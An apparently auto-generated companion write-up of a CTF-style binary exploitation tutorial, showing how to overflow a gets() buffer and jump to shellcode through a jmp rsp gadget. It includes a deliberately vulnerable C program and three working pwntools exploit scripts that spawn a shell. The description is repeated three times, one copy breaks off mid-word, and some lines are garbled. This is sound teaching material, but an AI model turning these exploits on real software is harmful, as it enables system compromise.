# Using RSP

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3C7E03BEE93F9349`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/stack/reliable-shellcode/using-rsp.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/reliable-shellcode/using-rsp.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

{% file src="../../../.gitbook/assets/rsp\_shellcode.zip" caption="Shellcode with RSP" %} You can ignore most of it as it's mostly there to accomodate the existence of jmp rsp - we don't actually want it called, so there's a negative if statement. {% hint style="info" %} The chance of jmp esp gadgets existing in the binary are incredible low, but what you often do instead is find a _sequence of bytes that code for jmp rsp_ and jump there - jmp rsp is \xff\xe4 in shellcode, so if there's is any part of the executable section with bytes in this order, they can be used as if they are a jmp rsp. {% endhint %}

## Concept

{% file src="../../../.gitbook/assets/rsp\_shellcode.zip" caption="Shellcode with RSP" %} You can ignore most of it as it's mostly there to accomodate the existence of jmp rsp - we don't actually want it called, so there's a negative if statement. {% hint style="info" %} The chance of jmp esp gadgets existing in the binary are incredible low, but what you often do instead is find a _sequence of bytes that code for jmp rsp_ and jump there - jmp rsp is \xff\xe4 in shellcode, so if there's is any part of the executable section with bytes in this order, they can be used as if they are a jmp rsp. {% endhint %}

## Objective

Reproduce the documented solution for Using RSP and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Source
- Solution
- Limited Space

## Tools

python, pwntools, file, radare2

## Phases

### exploitation: Source

{% file src="../../../.gitbook/assets/rsp\_shellcode.zip" caption="Shellcode with RSP" %} You can ignore most of it as it's mostly there to accomodate the existence of jmp rsp - we don't actually want it called, so there's a negative if statement. {% hint style="info" %} The chance of jmp esp gadgets existing in the binary are incredible low, but what you often do instead is find a _sequence of bytes that code for jmp rsp_ and jump there - jmp rsp is \xff\xe4 in shellcode, so if there's is any p

```c
#include 

int test = 0;

int main() {
    char input[100];

    puts("Get me with shellcode and RSP!");
    gets(input);

    if(test) {
        asm("jmp *%rsp");
        return 0;
    }
    else {
        return 0;
    }
}
```

### exploitation: Solution

Perform the documented Solution step.

```python
from pwn import *

elf = context.binary = ELF('./vuln')
p = process()

# we use elf.search() because we don't need those instructions directly,
# just anu sequence of \xff\xe4
jmp_rsp = next(elf.search(asm('jmp rsp')))

payload = flat(
    'A' * 120,                # padding
    jmp_rsp,                 # RSP will be pointing to shellcode, so we jump there
    asm(shellcraft.sh())     # place the shellcode
)

p.sendlineafter('RSP!\n', payload)
p.interactive()
```

### analysis: Limited Space

You won't always have enough overflow - perhaps you'll only have 7 or 8 bytes. What you can do in this scenario is make the shellcode after the RIP equivalent to something like Where 0x20 is the offset between the current value of RSP and the start of the buffer. In the buffer itself, we put the main shellcode. Let's try that! The 10 is just a placeholder. Once we hit the pause(), we attach with radare2 and set a breakpoint on the ret, then continue. Once we hit it, we find the beginning of the

```python
from pwn import *

elf = context.binary = ELF('./vuln')
p = process()

jmp_rsp = next(elf.search(asm('jmp rsp')))

payload = b'A' * 120
payload += p64(jmp_rsp)
payload += asm('''
    sub rsp, 10;
    jmp rsp;
''')

pause()
p.sendlineafter('RSP!\n', payload)
p.interactive()
```

**Expected:** sub rsp, 0x20
jmp rsp

### exploitation: Solution

We successfully pivoted back to our shellcode - and because all our addresses are relative, it's completely reliable! ASLR beaten with pure shellcode. {% hint style="warning" %} This is harder with PIE as the location of jmp rsp will change, so you might have to leak PIE base! {% endhint %}

```python
from pwn import *

elf = context.binary = ELF('./vuln')
p = process()

jmp_rsp = next(elf.search(asm('jmp rsp')))

payload = asm(shellcraft.sh())
payload = payload.ljust(120, b'A')
payload += p64(jmp_rsp)
payload += asm('''
    sub rsp, 128;
    jmp rsp;
''')        # 128 we found with r2

p.sendlineafter('RSP!\n', payload)
p.interactive()
```

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/stack/reliable-shellcode/using-rsp.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/reliable-shellcode/using-rsp.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
